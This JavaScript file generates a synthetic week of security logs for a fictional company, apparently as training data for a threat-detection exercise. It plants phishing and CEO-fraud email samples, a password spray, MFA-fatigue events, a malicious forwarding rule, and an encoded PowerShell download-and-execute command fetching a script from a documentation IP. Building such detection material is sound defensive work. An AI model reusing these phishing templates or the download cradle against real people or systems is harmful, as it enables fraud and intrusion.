/* Synthetic one-week log set for a FICTIONAL company, "Harbourline Supply Co."
 * Every name, domain and IP is invented. Domains use the reserved .example TLD and IPs come
 * from documentation ranges (198.51.100.0/24, 203.0.113.0/24, 198.18.0.0/15), so nothing points to a real organisation.
 * Seeded PRNG: the same data is generated on every load.
 */
(function (root) {
  'use strict';
  function rng(seed) { return function () { seed |= 0; seed = (seed + 0x6D2B79F5) | 0; let x = Math.imul(seed ^ (seed >>> 15), 1 | seed); x = (x + Math.imul(x ^ (x >>> 7), 61 | x)) ^ x; return ((x ^ (x >>> 14)) >>> 0) / 4294967296; }; }
  const pad = (n) => String(n).padStart(2, '0');
  const iso = (d, h, m, s) => { const x = new Date(Date.UTC(2026, 11, d, h, m, s || 0)); return x.toISOString().slice(0, 19); };
  const isoMs = (ms) => new Date(ms).toISOString().slice(0, 19);
  function b64utf16(str) {
    let bin = ''; for (const ch of str) { const c = ch.charCodeAt(0); bin += String.fromCharCode(c & 255, c >> 8); }
    return typeof btoa === 'function' ? btoa(bin) : Buffer.from(bin, 'binary').toString('base64');
  }

  const COMPANY = { name: 'Harbourline Supply Co.', domain: 'harbourline-supply.example', city: 'Burnaby, BC', staff: 14, note: 'Fictional wholesale packaging distributor' };
  const STAFF = [
    ['dana.whitfield', 'Dana Whitfield', 'Owner'], ['marco.silva', 'Marco Silva', 'Operations'], ['priya.nair', 'Priya Nair', 'Accounts payable'],
    ['ben.tran', 'Ben Tran', 'Sales'], ['lena.kowalski', 'Lena Kowalski', 'Sales'], ['omar.haddad', 'Omar Haddad', 'Warehouse lead'],
    ['grace.lim', 'Grace Lim', 'HR'], ['tom.becker', 'Tom Becker', 'IT (part-time)'], ['sofia.reyes', 'Sofia Reyes', 'Customer service'],
    ['kenji.mori', 'Kenji Mori', 'Customer service'], ['aisha.bello', 'Aisha Bello', 'Marketing'], ['luca.romano', 'Luca Romano', 'Warehouse'],
    ['hannah.cho', 'Hannah Cho', 'Bookkeeper'], ['ravi.patel', 'Ravi Patel', 'Purchasing'],
  ].map(([user, name, role], i) => ({ user, name, role, host: 'HL-LT-' + pad(i + 1), homeIp: '198.51.100.' + (40 + i) }));
  const OFFICE_IP = '198.51.100.10';
  const VAN = { city: 'Burnaby', country: 'CA', lat: 49.25, lon: -123.0 };
  const ATTACKER_IP = '203.0.113.45';
  const ATTACKER_GEO = { city: 'Frankfurt', country: 'DE', lat: 50.11, lon: 8.68 };
  const TRUSTED = ['harbourline-supply.example', 'northwind-packaging.example', 'fastfreight.example', 'coastal-bank.example', 'office365.com', 'microsoft.com'];

  function build() {
    const R = rng(20261215);
    const ev = [];
    let id = 0; const push = (e) => { e.id = 'E' + String(++id).padStart(5, '0'); ev.push(e); return e; };
    const workdays = [7, 8, 9, 10, 11];

    // ---------- normal activity ----------
    for (const s of STAFF) {
      for (const d of workdays) {
        const sessions = 1 + Math.floor(R() * 3);
        for (let k = 0; k < sessions; k++) {
          const h = 8 + Math.floor(R() * 9), m = Math.floor(R() * 60);
          const ip = R() < 0.7 ? OFFICE_IP : s.homeIp;
          if (R() < 0.08) push({ type: 'auth', ts: iso(d, h, m, 0), user: s.user, ip, result: 'fail', app: 'Microsoft 365', geo: VAN, reason: 'wrong password' });
          push({ type: 'auth', ts: iso(d, h, m, 20), user: s.user, ip, result: 'mfa_approved', app: 'Microsoft 365', geo: VAN });
          push({ type: 'auth', ts: iso(d, h, m, 25), user: s.user, ip, result: 'success', app: 'Microsoft 365', geo: VAN });
        }
        // normal DNS browsing
        const doms = ['outlook.office365.com', 'teams.microsoft.com', 'sharepoint.com', 'northwind-packaging.example', 'fastfreight.example', 'coastal-bank.example', 'news.example', 'maps.example', 'docs.example'];
        const n = 18 + Math.floor(R() * 16);
        for (let k = 0; k < n; k++) push({ type: 'dns', ts: iso(d, 8 + Math.floor(R() * 9), Math.floor(R() * 60), Math.floor(R() * 60)), host: s.host, user: s.user, query: doms[Math.floor(R() * doms.length)] });
        // normal uploads (OneDrive / SharePoint / email)
        const ups = 3 + Math.floor(R() * 4);
        for (let k = 0; k < ups; k++) push({ type: 'net', ts: iso(d, 8 + Math.floor(R() * 9), Math.floor(R() * 60)), host: s.host, user: s.user, dest: 'sharepoint.com', category: 'business', bytes_out: Math.round((8 + R() * 70) * 1e6) });
      }
      // a little weekend traffic
      for (const d of [12, 13]) if (R() < 0.6) push({ type: 'net', ts: iso(d, 10 + Math.floor(R() * 8), Math.floor(R() * 60)), host: s.host, user: s.user, dest: 'sharepoint.com', category: 'business', bytes_out: Math.round((5 + R() * 60) * 1e6) });
    }
    // Windows time sync: very regular, but harmless (on the allowlist)
    for (const host of ['HL-LT-01', 'HL-LT-06', 'HL-LT-09']) {
      let ms = Date.UTC(2026, 11, 7, 0, 7);
      while (ms < Date.UTC(2026, 11, 14)) { push({ type: 'dns', ts: isoMs(ms), host, query: 'time.windows.com' }); ms += 3600e3; }
    }
    // IT admin running normal PowerShell (should be reviewed, not alerted)
    push({ type: 'process', ts: iso(9, 16, 2), host: 'HL-LT-08', user: 'tom.becker', parent: 'explorer.exe', process: 'powershell.exe', cmdline: "Get-Service | Where-Object Status -eq 'Stopped' | Select-Object Name" });
    push({ type: 'process', ts: iso(10, 9, 30), host: 'HL-LT-08', user: 'tom.becker', parent: 'explorer.exe', process: 'powershell.exe', cmdline: 'Get-WindowsUpdateLog -LogPath C:\\temp\\wu.log' });

    // normal inbound email (including a legit-but-urgent vendor notice)
    const inbox = (o) => push(Object.assign({ type: 'email', direction: 'in', auth: { spf: 'pass', dkim: 'pass', dmarc: 'pass' }, links: [], attachments: [] }, o));
    inbox({ ts: iso(7, 9, 5), to: 'ravi.patel', from: '"Northwind Packaging" <orders@northwind-packaging.example>', subject: 'Order NP-4471 shipped', body: 'Your order has shipped. Tracking available in your portal.', links: [{ text: 'View order', href: 'https://portal.northwind-packaging.example/orders/4471' }] });
    inbox({ ts: iso(8, 13, 40), to: 'dana.whitfield', from: '"Coastal Bank" <alerts@coastal-bank.example>', subject: 'Statement ready', body: 'Your December statement is available. Sign in to online banking to view it.', links: [{ text: 'coastal-bank.example', href: 'https://www.coastal-bank.example/statements' }] });
    inbox({ ts: iso(9, 8, 15), to: 'omar.haddad', from: '"FastFreight" <dispatch@fastfreight.example>', subject: 'Urgent: pickup window changed to today 3 pm', body: 'Urgent: the pickup for tomorrow moved to today at 3 pm. Reply if this does not work.' });
    inbox({ ts: iso(10, 11, 0), to: 'aisha.bello', from: '"Packaging Weekly" <news@packaging-weekly.example>', subject: 'This week in packaging', body: 'Industry news and trends for the week.', links: [{ text: 'Read online', href: 'https://packaging-weekly.example/issue/212' }] });

    // ================= SCENARIO 1: credential phish → spray → MFA fatigue → inbox rule (BEC set-up) =================
    const p1 = inbox({ ts: iso(7, 10, 12), to: 'priya.nair', from: '"Northwind Packaging Accounts" <ar@northwlnd-packaging.example>', reply_to: 'collect-ar@mailbox-relay.example',
      subject: 'URGENT: Updated banking details for invoice INV-20931', auth: { spf: 'pass', dkim: 'none', dmarc: 'fail' },
      body: 'Hello Priya, our bank details have changed. Please sign in to our invoice portal today to confirm the new account number before payment is released. Invoices not confirmed within 24 hours will be marked overdue.',
      links: [{ text: 'https://portal.northwind-packaging.example/invoices', href: 'https://northwind-packaging.portal-verify.example/login' }] });
    push({ type: 'url_click', ts: iso(7, 10, 20), user: 'priya.nair', email_id: p1.id, url: 'https://northwind-packaging.portal-verify.example/login' });
    // overnight password spray across staff from the attacker IP
    let ms = Date.UTC(2026, 11, 8, 2, 10);
    for (const s of STAFF.filter((x) => x.user !== 'priya.nair')) {
      const tries = 1 + Math.floor(R() * 2);
      for (let k = 0; k < tries; k++) { push({ type: 'auth', ts: isoMs(ms), user: s.user, ip: ATTACKER_IP, result: 'fail', app: 'Microsoft 365', geo: ATTACKER_GEO, reason: 'wrong password' }); ms += (40 + Math.floor(R() * 60)) * 1000; }
    }
    // stolen password works for priya on first try
    push({ type: 'auth', ts: iso(8, 2, 38), user: 'priya.nair', ip: ATTACKER_IP, result: 'success', app: 'Microsoft 365', geo: ATTACKER_GEO, note: 'password accepted, MFA pending' });
    for (let k = 0; k < 11; k++) push({ type: 'auth', ts: isoMs(Date.UTC(2026, 11, 8, 2, 39) + k * 75e3), user: 'priya.nair', ip: ATTACKER_IP, result: 'mfa_denied', app: 'Microsoft 365', geo: ATTACKER_GEO });
    push({ type: 'auth', ts: iso(8, 2, 53), user: 'priya.nair', ip: ATTACKER_IP, result: 'mfa_approved', app: 'Microsoft 365', geo: ATTACKER_GEO });
    push({ type: 'auth', ts: iso(8, 2, 53, 30), user: 'priya.nair', ip: ATTACKER_IP, result: 'success', app: 'Microsoft 365', geo: ATTACKER_GEO });
    push({ type: 'mailbox_rule', ts: iso(8, 2, 58), user: 'priya.nair', ip: ATTACKER_IP, rule_name: '.', conditions: 'subject or body contains "invoice", "payment", "bank"', forward_to: 'pn-archive@mailbox-relay.example', actions: 'forward, mark as read, move to RSS Feeds' });

    // ================= SCENARIO 2: CEO impersonation / gift-card BEC (no link, no attachment) =================
    inbox({ ts: iso(10, 14, 5), to: 'hannah.cho', from: '"Dana Whitfield" <dana.whitfield.office@freemail.example>', auth: { spf: 'pass', dkim: 'pass', dmarc: 'pass' },
      subject: 'Quick favour - need this today', body: "Hannah, I'm in a meeting and can't talk. I need you to wire $8,400 to a new supplier today. Keep this between us for now, I'll explain later. Reply and I'll send the bank details." });

    // ================= SCENARIO 3: macro document → encoded PowerShell → DNS beacon =================
    inbox({ ts: iso(9, 11, 31), to: 'marco.silva', from: '"FastFreight Logistics" <logistics-update@fastfreight-notice.example>', auth: { spf: 'fail', dkim: 'none', dmarc: 'fail' },
      subject: 'Q1 shipping schedule - action required', body: 'Please review the attached Q1 shipping schedule and enable editing to see the full table.', attachments: ['Shipping_Schedule_Q1.docm'], opened: true });
    const cmd = "IEX (New-Object Net.WebClient).DownloadString('http://198.18.0.77/s.ps1')";
    push({ type: 'process', ts: iso(9, 11, 42, 10), host: 'HL-LT-02', user: 'marco.silva', parent: 'WINWORD.EXE', process: 'powershell.exe', cmdline: 'powershell.exe -NoP -W Hidden -enc ' + b64utf16(cmd) });
    ms = Date.UTC(2026, 11, 9, 11, 45);
    for (let k = 0; k < 320; k++) { push({ type: 'dns', ts: isoMs(ms), host: 'HL-LT-02', user: 'marco.silva', query: 'q7x9kz2mvt4b.cdn-sync.example' }); ms += (60 + (R() * 4 - 2)) * 1000; }

    // ================= SCENARIO 4: possible VPN "impossible travel" (likely benign) =================
    push({ type: 'auth', ts: iso(11, 9, 2), user: 'lena.kowalski', ip: OFFICE_IP, result: 'success', app: 'Microsoft 365', geo: VAN });
    push({ type: 'auth', ts: iso(11, 9, 40), user: 'lena.kowalski', ip: '198.51.100.201', result: 'success', app: 'Microsoft 365', geo: { city: 'Montreal', country: 'CA', lat: 45.5, lon: -73.57 } });

    // ================= SCENARIO 5: big off-hours upload to file sharing =================
    push({ type: 'auth', ts: iso(13, 2, 5), user: 'ben.tran', ip: STAFF[3].homeIp, result: 'success', app: 'Microsoft 365', geo: VAN });
    push({ type: 'net', ts: iso(13, 2, 14), host: 'HL-LT-04', user: 'ben.tran', dest: 'files.dropshare.example', category: 'file-sharing', bytes_out: 4.6e9 });

    ev.sort((a, b) => (a.ts < b.ts ? -1 : a.ts > b.ts ? 1 : 0));
    return ev;
  }

  const CONTEXT = {
    company: COMPANY,
    trustedDomains: TRUSTED,
    staffNames: STAFF.map((s) => s.name),
    internalIps: [OFFICE_IP],
    dnsAllowlist: ['windows.com', 'microsoft.com', 'office365.com'],
    hostOwner: Object.fromEntries(STAFF.map((s) => [s.host, s.user])),
    staff: STAFF,
  };

  const SAMPLE_EMAILS = {
    'Fake vendor (invoice portal)': `From: "Northwind Packaging Accounts" <ar@northwlnd-packaging.example>
Reply-To: collect-ar@mailbox-relay.example
To: priya.nair@harbourline-supply.example
Subject: URGENT: Updated banking details for invoice INV-20931
Authentication-Results: mx.harbourline-supply.example; spf=pass; dkim=none; dmarc=fail

Hello Priya, our bank details have changed. Please sign in to our invoice portal today to confirm the new account number before payment is released.
<a href="https://northwind-packaging.portal-verify.example/login">https://portal.northwind-packaging.example/invoices</a>
Invoices not confirmed within 24 hours will be marked overdue.`,
    'CEO gift-card / wire request': `From: "Dana Whitfield" <dana.whitfield.office@freemail.example>
To: hannah.cho@harbourline-supply.example
Subject: Quick favour - need this today

Hannah, I'm in a meeting and can't talk. I need you to wire $8,400 to a new supplier today. Keep this between us for now, I'll explain later.`,
    'Real vendor notice (safe)': `From: "FastFreight" <dispatch@fastfreight.example>
To: omar.haddad@harbourline-supply.example
Subject: Urgent: pickup window changed to today 3 pm
Authentication-Results: mx.harbourline-supply.example; spf=pass; dkim=pass; dmarc=pass

Urgent: the pickup for tomorrow moved to today at 3 pm. Reply if this does not work.`,
  };

  const api = { build, CONTEXT, SAMPLE_EMAILS };
  if (typeof module !== 'undefined' && module.exports) module.exports = api; else root.ShieldData = api;
})(typeof window !== 'undefined' ? window : globalThis);
